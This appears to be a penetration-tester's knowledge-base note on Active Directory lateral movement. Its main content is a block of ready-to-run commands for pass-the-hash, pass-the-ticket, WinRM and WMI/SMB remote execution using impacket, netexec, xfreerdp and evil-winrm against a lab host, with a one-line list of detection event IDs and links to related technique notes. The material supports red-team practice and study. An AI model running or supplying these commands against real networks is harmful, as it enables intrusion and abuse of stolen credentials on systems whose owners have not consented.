---
note_id: AD-P5
title: "Lateral Movement"
type: phase_moc
impact_tier: moc
canvas_node_id: ce1ef2193559
tags: [active-directory, phase-moc]
aliases: ["Lateral Movement"]
---

# Lateral Movement

---

### Objective
Move host-to-host using hashes, tickets, or delegated access.

### Exhaustive commands
```bash
# ── Pass-the-Hash ─────────────────────────────────────────────────────
impacket-psexec -hashes :<nt> corp.local/admin@10.10.10.6
nxc smb 10.10.10.6 -u admin -H <nt>
xfreerdp /v:10.10.10.6 /u:admin /pth:<nt> /cert-ignore

# ── Pass-the-Ticket ───────────────────────────────────────────────────
export KRB5CCNAME=ticket.ccache
impacket-psexec -k -no-pass corp.local/admin@10.10.10.6

# ── WinRM ─────────────────────────────────────────────────────────────
evil-winrm -i 10.10.10.6 -u admin -H <nt>

# ── WMI ───────────────────────────────────────────────────────────────
impacket-wmiexec corp.local/admin:'Password123!'@10.10.10.6
impacket-wmiexec -hashes :<nt> corp.local/admin@10.10.10.6

# ── SMB ───────────────────────────────────────────────────────────────
impacket-psexec corp.local/admin:'Password123!'@10.10.10.6
```

### Detection
**4624 Type 3/10**, **7045** service creation, **4688 parent `WmiPrvSE.exe`**, WinRM 91/168.

---

## Connections
- **Parent MOC:** [[05 - Lateral Movement]]
- **Upstream / Prerequisites:** [[04 - Domain Privilege Escalation]] *(Stage 4 -> 5)*
- **Downstream / Next Steps:** [[06 - Domain Persistence & Dominance]] *(Stage 5 -> 6)*

### Techniques in This Phase
- [[WMI - WinRM - SMB remote execution]] (`AD-5-01`)
- [[Pass-the-hash]] (`AD-5-02`)
- [[Fileless WMI event-subscription execution]] (`AD-5-03`)
- [[Overpass-the-hash]] (`AD-5-04`)
- [[Pass-the-ticket]] (`AD-5-05`)
- [[RDP lateral movement & session hijacking]] (`AD-5-06`)
- **Visual Map:** [[AD.canvas]]
